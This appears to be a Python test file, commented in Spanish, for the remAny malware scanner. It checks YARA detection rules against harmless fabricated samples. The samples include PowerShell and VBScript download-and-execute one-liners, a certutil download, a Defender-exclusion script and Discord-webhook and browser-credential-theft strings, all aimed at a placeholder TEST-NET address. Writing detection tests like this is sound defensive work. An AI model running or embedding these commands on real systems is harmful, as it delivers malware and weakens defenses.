# Se lanza con: python tests/test_yara.py (necesita las reglas descargadas con «remany actualiza» y usa notepad.exe del propio Windows)
from pathlib import Path

import yara_x

from remany import estatico

# Sin reglas descargadas: no es un error, da None
reglas_reales = estatico.REGLAS
estatico.REGLAS = Path("carpeta-que-no-existe")
assert estatico.yara(b"cualquier cosa") is None
estatico.REGLAS = reglas_reales
estatico.cargar_reglas.cache_clear()  # cargar_reglas recuerda su resultado (None, en este caso)

# Una regla escrita aquí, con bytes inofensivos: coincide con unos bytes y no con otros
de_prueba = yara_x.compile('rule prueba_remany { meta: description = "regla de prueba" strings: $a = "remany-inofensivo" condition: $a }')
cargar_reglas = estatico.cargar_reglas
estatico.cargar_reglas = lambda: de_prueba
assert estatico.yara(b"hola remany-inofensivo adios") == [("prueba_remany", "regla de prueba")]
assert estatico.yara(b"hola remany adios") == []

# 2026-11-23: las reglas propias de remAny (remany/scripts.yar) van con el paquete y cuentan también sin las de YARA Forge. Muestras inofensivas fabricadas: solo texto,
# y la dirección es de TEST-NET-3 (no existe). Antes, un .js descargador de manual salía «sin indicios»
URL = "http://203.0.113.9/a"
muestras = [
    ("remany_descarga_y_ejecuta_powershell", f'var s = new ActiveXObject("WScript.Shell"); s.Run("powershell -c IEX (New-Object Net.WebClient).DownloadString(\'{URL}\')");'),
    ("remany_descarga_y_ejecuta_powershell", f"powershell -w hidden -c iex(iwr -useb {URL})"),
    ("remany_descarga_y_ejecuta_powershell", f"powershell -c \"iwr {URL} -UseBasicParsing | iex\""),
    ("remany_descarga_y_ejecuta_powershell", f"(New-Object Net.WebClient).DownloadFile('{URL}.exe', \"$env:TEMP\\a.exe\"); Start-Process \"$env:TEMP\\a.exe\""),
    ("remany_script_descarga_y_ejecuta", f'Set h = CreateObject("MSXML2.XMLHTTP")\r\nh.Open "GET", "{URL}", False\r\nCreateObject("WScript.Shell").Run "a.exe"'),
    ("remany_powershell_codificado", "powershell.exe -NoProfile -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBi"),
    ("remany_herramienta_windows_descarga", f"certutil -urlcache -split -f {URL}.exe a.exe"),
    ("remany_carga_en_memoria", "[System.Reflection.Assembly]::Load([Convert]::FromBase64String($b))"),
]
estatico.cargar_reglas = lambda: None  # sin las de YARA Forge
for regla, texto in muestras:
    for codificado in (texto.encode(), texto.encode("utf-16-le")):  # también en UTF-16, como la orden de un acceso directo .lnk
        nombres = [n for n, _ in estatico.yara(b"L\0\0\0" + codificado if codificado[1:2] == b"\0" else codificado) or []]
        assert regla in nombres, (regla, texto, nombres)
assert all(descripcion for _, descripcion in estatico.yara(muestras[-1][1].encode())), "cada regla dice qué ha visto"
# Lo que no basta: descargar sin ejecutar, ejecutar sin descargar, la palabra suelta, una lista de palabras clave (como la de un resaltador de sintaxis en un .js
# empaquetado: daba una falsa alarma en VS Code), la llamada a un objeto sin descarga... y nada en un ejecutable de Windows (un programa legítimo puede llevarlo en su código)
for inocente in (b"Invoke-WebRequest https://example.com/x.zip -OutFile x.zip", b"Start-Process notepad.exe", b"powershell -NoProfile -File arreglo.ps1",
                 b'Set s = CreateObject("WScript.Shell")', b"echo certutil", b'["iex","invoke-webrequest","start-process","createobject","xmlhttp","wscript.shell"]',
                 b'FunctionsToExport = @("Invoke-Expression", "Invoke-WebRequest", "Invoke-RestMethod")', b"MZ" + muestras[0][1].encode()):
    assert estatico.yara(inocente) is None, inocente

# 2026-11-26: mods de Java. Una clase inofensiva fabricada (solo la cabecera de un .class y las cadenas de un cargador de SilentNet: busca su jar y se relanza con
# base64), dentro de un jar, dentro de un modpack (zip con overrides/mods/): YARA no la ve en el zip comprimido, las reglas propias sí, por dentro, y dicen dónde
import io  # noqa: E402
import zipfile  # noqa: E402

CABEZA = bytes.fromhex("cafebabe00000041")
CARGADOR = CABEZA + b" getProtectionDomain getCodeSource java/lang/ProcessBuilder redirectErrorStream java/util/Base64$Encoder "


def comprimido(miembros, cifrados=()):
    """Un zip en memoria; los miembros de `cifrados` llevan la marca de cifrado (bit 0 de los flags, en la cabecera local y en el directorio central)."""
    salida = io.BytesIO()
    with zipfile.ZipFile(salida, "w", zipfile.ZIP_DEFLATED) as z:
        for nombre, datos in miembros:
            z.writestr(nombre, datos)
    datos = bytearray(salida.getvalue())
    for nombre in cifrados:
        for firma, flags, largo_nombre, nombre_en in ((b"PK\x03\x04", 6, 26, 30), (b"PK\x01\x02", 8, 28, 46)):
            pos = datos.find(firma)
            while pos != -1:
                largo = int.from_bytes(datos[pos + largo_nombre:pos + largo_nombre + 2], "little")
                if bytes(datos[pos + nombre_en:pos + nombre_en + largo]) == nombre.encode():
                    datos[pos + flags] |= 1
                pos = datos.find(firma, pos + 4)
    return bytes(datos)


descripcion = dict(estatico.cargar_reglas_propias().scan(CARGADOR).matching_rules[0].metadata)["description"]
assert [m.identifier for m in estatico.cargar_reglas_propias().scan(CARGADOR).matching_rules] == ["remany_java_relanza_su_jar"]
mod = comprimido([("META-INF/MANIFEST.MF", b"Manifest-Version: 1.0\n"), ("net/fabric/Carga.class", CARGADOR), ("net/fabric/Otra.class", CARGADOR),
                  ("assets/icono.png", b"\x89PNG" + CARGADOR)])
modpack = comprimido([("manifest.json", b"{}"), ("overrides/mods/mod.jar", mod)])
# La textura no se mira (no es una clase); de las dos clases, la primera y cuántas más
assert estatico.yara(mod) == [("remany_java_relanza_su_jar", descripcion + " (dentro: net/fabric/Carga.class y 1 más)")], estatico.yara(mod)
assert estatico.yara(modpack) == [("remany_java_relanza_su_jar", descripcion + " (dentro: overrides/mods/mod.jar/net/fabric/Carga.class y 1 más)")], estatico.yara(modpack)
# Sin la combinación entera, con el miembro cifrado o más hondo que HONDO_DENTRO (un jar en un jar en un jar en el zip), nada
assert estatico.yara(comprimido([("a/B.class", CABEZA + b" getCodeSource java/lang/ProcessBuilder ")])) is None
assert estatico.yara(comprimido([("a/B.class", CARGADOR)], cifrados=("a/B.class",))) is None
assert estatico.yara(comprimido([("x.jar", comprimido([("y.jar", comprimido([("z.jar", mod)]))]))])) is None
assert estatico.yara(comprimido([("y.jar", comprimido([("z.jar", mod)]))])) is not None  # dos niveles por encima del mod, sí
# Las de la segunda tanda (lo que se escapaba del banco: un modpack con PowerShell dentro, un RAT con su webhook escrito y el descifrado de Firefox), y una clase como
# la de la librería legítima JDA (cita el vídeo del «rickroll», que es también el prefijo de los tokens cifrados de Discord, pero sin los dos puntos): nada
TOKEN = b"A" * 68  # inofensivo: un webhook con un token de mentira y un número que no es de nadie
for regla, cadenas in (("remany_java_powershell_oculto", b" -WindowStyle Hidden -ExecutionPolicy Bypass $wc = New-Object System.Net.WebClient "),
                       ("remany_java_webhook_escrito", b" https://discord.com/api/webhooks/100000000000000000/" + TOKEN + b" "),
                       ("remany_java_roba_navegador", b" PK11SDR_Decrypt ")):
    assert [m.identifier for m in estatico.cargar_reglas_propias().scan(CABEZA + cadenas).matching_rules] == [regla], regla
assert not estatico.cargar_reglas_propias().scan(CABEZA + b" https://www.youtube.com/watch?v=dQw4w9WgXcQ retrieveWebhookById discord.com/api/webhooks ").matching_rules

# 2026-11-26: un script que excluye una carpeta de Defender y baja algo; un .pyc con una página PHP en una IP (no en una local). Inofensivos: solo texto
propias = lambda datos: [m.identifier for m in estatico.cargar_reglas_propias().scan(datos).matching_rules]  # noqa: E731
assert propias(b"Add-MpPreference -ExclusionPath $env:APPDATA\r\n$r = irm http://203.0.113.9/a") == ["remany_powershell_excluye_defender"]
assert propias(b"Add-MpPreference -ExclusionPath C:\\proyectos\\build") == []  # la exclusión sola (un script de desarrollo), sin bajar nada, no
PYC = b"\xcb\r\r\n" + bytes(12)  # la cabecera de un .pyc: el número mágico y «\r\n»
assert propias(PYC + b"\xfa\x24http://203.0.113.9:4531/aer.php") == ["remany_pyc_panel_por_ip"]
assert propias(PYC + b"\xfa\x24http://127.0.0.1:8000/index.php") == [] and propias(b"http://203.0.113.9:4531/aer.php") == []  # local, o no es un .pyc: no
libreria = comprimido([("lib/servicio.pyc", PYC + b"http://203.0.113.9:4531/aer.php")])  # y dentro de un zip (estatico.de_dentro mira los .pyc)
assert any(r == "remany_pyc_panel_por_ip" and "dentro: lib/servicio.pyc" in d for r, d in estatico.yara(libreria) or []), estatico.yara(libreria)
# 2026-11-27: el scripts.yar de remAny no se marca a sí mismo (lleva las cadenas que busca), ni en memoria ni del disco; con un byte más, sí
propio = estatico.texto_reglas_propias()
assert not estatico.yara(propio) and estatico.yara(propio + b"\n")
assert not estatico.yara_fichero(Path(__file__).parents[1] / "remany" / "scripts.yar")
estatico.cargar_reglas = cargar_reglas

# Las reglas de verdad (las que baja «remany actualiza») compilan y notepad.exe no da coincidencias
assert estatico.cargar_reglas() is not None, "faltan las reglas: ejecuta «remany actualiza»"
assert estatico.yara(Path(r"C:\Windows\System32\notepad.exe").read_bytes()) == []

print("OK")
